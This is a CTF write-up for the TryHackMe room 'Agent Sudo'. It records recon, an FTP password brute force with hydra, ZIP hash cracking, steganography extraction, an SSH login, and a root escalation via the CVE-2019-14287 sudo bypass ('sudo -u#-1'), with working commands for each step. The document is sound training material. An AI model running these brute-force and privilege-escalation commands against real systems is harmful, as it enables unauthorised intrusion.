# Agent Sudo

| Field | Value |
| --- | --- |
| Platform | TryHackMe |
| Difficulty | Easy |
| Link | https://tryhackme.com/room/agentsudoctf |
| Plan phase | 1.3 Easy CTFs II |
| Date | 2026-12-13 |
| Time spent | ~1.5 h |

## Summary
Apache box that gates a hidden page behind a custom `User-Agent`, revealing
agent **chris**. FTP brute force → steganography + a password-protected ZIP →
SSH as **james**. Root via **CVE-2019-14287** (sudo `!root` bypass).

## Recon
```bash
nmap -sC -sV -oN nmap/initial 10.114.148.24
nmap -p- --min-rate 5000 -oN nmap/allports 10.114.148.24
```
**Open ports & services:**

| Port | Service | Version | Notes |
| --- | --- | --- | --- |
| 21 | FTP | vsftpd | Brute-forced later |
| 22 | SSH | OpenSSH | Final login as james |
| 80 | HTTP | Apache | Hidden page via User-Agent |

## Enumeration
- Web root hints that agents must set their codename as `User-Agent`.
- Set `User-Agent: C` (Firefox "User-Agent Switcher" plugin) → redirect to
  `http://10.114.148.24/agent_C_attention.php`.
- Page reveals agent **chris** and that his password is weak.
- FTP brute force (faster than SSH, no rate-limit):
  ```bash
  hydra -l chris -P /usr/share/wordlists/rockyou.txt ftp://10.114.148.24
  ```
  → `chris:crystal`
- FTP contents: `cutie.png`, `cute-alien.jpg`, `To_agentR.txt`.

## Initial Access (Foothold)
`cutie.png` hides an embedded encrypted ZIP:
```bash
binwalk -e cutie.png
cd _cutie.png.extracted
zip2john 8702.zip > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt   # → alien
```
ZIP → `To_agentR.txt` with base64 `QXJlYTUx`:
```bash
echo QXJlYTUx | base64 -d          # → Area51
```
Steganography on `cute-alien.jpg` (passphrase Area51):
```bash
stegseek cute-alien.jpg /usr/share/wordlists/rockyou.txt
cat cute-alien.jpg.out              # "Hi james ... password is hackerrules!"
```
SSH foothold:
```bash
ssh james@10.114.148.24             # hackerrules!
```
OSINT: `Alien_autospy.jpg` → reverse image search → "Roswell alien autopsy".

## Privilege Escalation
```bash
sudo -l            # (ALL, !root) /bin/bash
sudo --version     # 1.8.21p2  → < 1.8.28 → CVE-2019-14287
sudo -u#-1 /bin/bash
id                 # uid=0(root)
```
Sudo doesn't validate the runas UID; `-u#-1` resolves to `0` (root),
bypassing the `!root` blacklist (which only blocks the *name* "root").

## Flags
- [x] user — `/home/james/user_flag.txt`
- [x] root — `/root/root.txt`

## Lessons Learned
- New technique or tool: `User-Agent` fuzzing to unlock hidden pages;
  `binwalk -e` + `zip2john` chain; CVE-2019-14287 (`sudo -u#-1`).
- Mistake to avoid next time: brute-forced SSH first (slow) instead of FTP;
  tried to crack an OSINT-only image with stegseek. Identify the challenge
  *type* (technical vs OSINT) before picking a tool.
- Add to Obsidian notes: `(ALL, !root)` + sudo < 1.8.28 = instant CVE-2019-14287.
  binwalk/steghide must point at the *extracted* file, not the container.

## References
- CVE-2019-14287 — https://www.exploit-db.com/exploits/47502